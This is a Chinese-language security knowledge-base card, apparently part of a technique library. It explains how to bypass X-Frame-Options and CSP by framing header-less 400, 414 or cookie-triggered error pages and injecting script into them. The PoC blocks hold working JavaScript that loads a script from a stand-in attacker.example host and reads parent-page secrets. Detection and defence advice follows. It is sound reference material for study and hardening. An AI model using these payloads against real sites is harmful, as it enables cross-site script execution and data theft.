---
id: web-generic-xss-xfo-csp-missing-error-response-force-iframe-400-414-cookie
title: X-Frame-Options/CSP 只保护 200 响应：畸形路径 /%2e%2e%2f 造 400、超长 URL 造 414、巨型 Cookie 令服务器报错，iframe 无保护头的错误页后注入脚本
type: scenario
domain: web
path: web/generic/xss
technique: xfo-csp-missing-error-response-force-iframe-400-414-cookie
tags:
- xss
- csp
- csp-bypass
- iframe
- x-frame-options
- error-page
- nginx
- cookie
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1454
  verified_at: '2026-12-21T04:51:54+08:00'
  notes: 已对照原文及图 06/07 核对：/%2e%2e%2f 实际请求 /..%2f 返回 400 Bad Request，20000 字节长 URL 返回 414 Request-URI Too Large，巨型 cookie（5×4000）令服务器报错；错误页无 XFO/CSP，iframe 加载后向其 document 注入脚本，与截图一致。
url: /docs/web/generic/xss/web-generic-xss-xfo-csp-missing-error-response-force-iframe-400-414-cookie/
draft: false
kb_aliases:
- 错误页无 X-Frame-Options
- 414 Request-URI Too Large iframe
- 400 Bad Request iframe 绕过 XFO
- '%2e%2e%2f 400'
- 超长 URL 8k 上限
- cookie 炸弹触发服务器错误
- XFO Deny 错误页绕过
---

## 一句话结论

很多站点只对 200-OK 响应设置 `X-Frame-Options: Deny`（及 CSP），而 Web 服务器自动生成的错误响应（400/404/414/500）通常不带这些保护头；把 iframe 的 src 指向可强制出错的同源 URL——如畸形路径 `/%2e%2e%2f`（浏览器发成 `/..%2f`，nginx 返回 400 Bad Request）或 `"/" + "A".repeat(20000)`（超过 nginx/Apache 默认约 8kB 的 URL 上限，返回 414 Request-URI Too Large）——或被巨型 cookie（5×4000 字节）撑出错误响应后，该错误页能被 iframe 正常嵌入且无 CSP，再向其 document 注入外链 script 即可执行并读取父页数据。

## 原理

- **保护头只挂在部分响应上**：`X-Frame-Options`/CSP 往往由应用或 nginx 配置只对正常（200）响应添加；扫描器/不存在的页面/请求被拒时返回的服务器默认错误页（nginx 的 400/404/414 页、Apache 默认页等）不会带这些头。原文的观察：很多资源只为含 200 代码的响应提供 X-Frame-Options，而未给含 404 代码的响应提供。
- **错误页同样可当同源文档用**：错误页与目标同源，被 iframe 加载后父页仍能访问其 `contentWindow.document` 并追加 `<script>`；由于该文档没有 CSP/XFO，脚本能加载外域 JS 并读父窗口（`top`/`parent`），与“同源无 CSP 头资源 iframe”手法相同。
- **如何强制错误**（原文给出多种）：
  - **404**：访问不存在的路径；
  - **400（畸形路径）**：`/../` 会被浏览器在发送前规范化成 `/`，所以用百分号编码点号与斜线：`frame.src="/%2e%2e%2f"`，控制台显示实际请求 `GET http://host/..%2f` → `400 (Bad Request)`；也可传非法编码路径如 `/％`、`/%%z`；
  - **414（超长 URL）**：nginx/Apache 等默认 URL 长度上限通常不超过 8kB，浏览器能发出更长的 URL：`frame.src = "/" + "A".repeat(20000)` → `414 Request-URI Too Large`；
  - **巨型 Cookie 触发错误**：`for(var i=0;i<5;i++){document.cookie=i+"="+"a".repeat(4000)}` 写入 5 个约 4KB 的 cookie 后，访问任何地址都会让服务器返回错误（通常无 XFO/CSP）；事后再 `document.cookie=i+"="` 删除；
  - 其他：超长 POST、触发 500 等。

## 触发条件

- 目标对 200 响应设置了 `X-Frame-Options: Deny`（阻止 iframe 嵌入正常页面）和/或 CSP，但对错误响应没有相同保护头。
- 攻击者能在同源页面注入 HTML/JS（反射/存储/DOM XSS、HTML 注入）。
- Web 服务器对畸形 URI 回 400、对超长 URI 回 414，或 Cookie 过大触发错误响应（nginx/Apache 默认行为）。
- 错误页与父页同源；未被 `frame-ancestors`/XFO 统一覆盖。

## 利用步骤

1. 确认 200 响应的 XFO Deny / CSP 会拦截 iframe 嵌入与脚本加载。
2. 让服务器返回错误页：试 `frame.src="/%2e%2e%2f"`（400）或 `"/"+"A".repeat(20000)`（414）；亦可 404 路径、畸形编码 `/％`、巨型 cookie。
3. 等 iframe onload（错误页已渲染）。
4. 向 `pwn.contentWindow.document.body`（或 `frames[0].document.head`）append `<script src="//attacker.example/csp.js">`（或 `data:text/javascript,...`）。
5. 脚本在无 CSP 的错误页文档执行：读 `top.secret` / 父页 DOM 并外带。

## PoC

```javascript
// 方式 A：畸形路径触发 400 Bad Request（nginx 默认错误页无 XFO/CSP）
frame = document.createElement("iframe");
frame.src = "/%2e%2e%2f";            // 控制台实际请求：GET http://target/..%2f -> 400
document.body.appendChild(frame);

// 方式 B：超长 URL 触发 414 Request-URI Too Large
frame2 = document.createElement("iframe");
frame2.src = "/" + "A".repeat(20000); // 超过 nginx/apache 默认 ~8kB URL 上限
document.body.appendChild(frame2);

// 错误页加载后向其中注入脚本（与“同源无 CSP 头资源 iframe”同一收尾）
script = document.createElement('script');
script.src = '//attacker.example/csp.js';
window.frames[0].document.head.appendChild(script);
```

```javascript
// 方式 C：巨型 cookie 让任意请求出错（原文步骤）
for (var i = 0; i < 5; i++) { document.cookie = i + "=" + "a".repeat(4000); }
f = document.createElement("iframe"); f.id = "pwn"; f.src = "/";   // 此时服务器返回错误页（无 XFO/CSP）
f.onload = () => {
  for (var i = 0; i < 5; i++) { document.cookie = i + "="; }        // 删除巨型 cookie
  x = document.createElement('script');
  x.src = 'data:,alert("Pwned " + top.secret.textContent)';
  pwn.contentWindow.document.body.appendChild(x);
};
document.body.appendChild(f);
```

## 变体与关联

- **前置条件/同族手法**：[[web-generic-xss-csp-self-iframe-static-resource-no-csp-script-inject]]——用同源无 CSP 头的静态资源（robots.txt/favicon/css/js）造无 CSP 的同源 iframe 文档；本卡是在 200 响应都带 X-Frame-Options: Deny 时，改用错误页（400/414/404/500）取得同样无保护头的同源文档。
- **关联**：[[web-generic-xss-csp-self-error-page-script-src-srcdoc]]（错误页回显路径直接当 JS 源 + srcdoc 执行）、[[web-generic-xss-nginx-add-header-location-override-security-headers-lost]]（nginx `add_header` 继承缺失导致安全头丢失的配置根因）。
- **变体（强制错误的手段）**：404 不存在路径；非法编码路径 `/％`、`/%%z`；超长 POST；触发 500。
- **边界**：若 nginx 用 `add_header ... always` 或应用层对错误响应也统一加了 XFO/CSP，该绕过失效；服务器 URL 长度上限/请求头上限可配置，需按目标实测；错误页若被 WAF/自定义错误页覆盖并带保护头同样失效。

## 检测与防御

- **防御（原文建议）**：X-Frame-Options/CSP 头应出现在所有页面上，包括 Web 服务器返回的错误页面（nginx 用 `add_header ... always` 或 `error_page` 内部跳转到带头的页面）；从 `Content-Security-Policy-Report-Only: default-src 'none'` 起步逐步放行；用 nonce/hash 替代 `unsafe-inline`。
- **补充**：统一对 4xx/5xx 响应加 XFO/CSP；限制 URL 长度与请求头大小；错误页不回显请求路径原文。
- **检测**：日志中出现超长 URL（>8kB）、`..%2f` 类畸形路径、超大 Cookie 头后紧跟 iframe 加载错误页的请求；CSP 违规上报；同源页面出现指向错误路径的 iframe 并访问其 document。
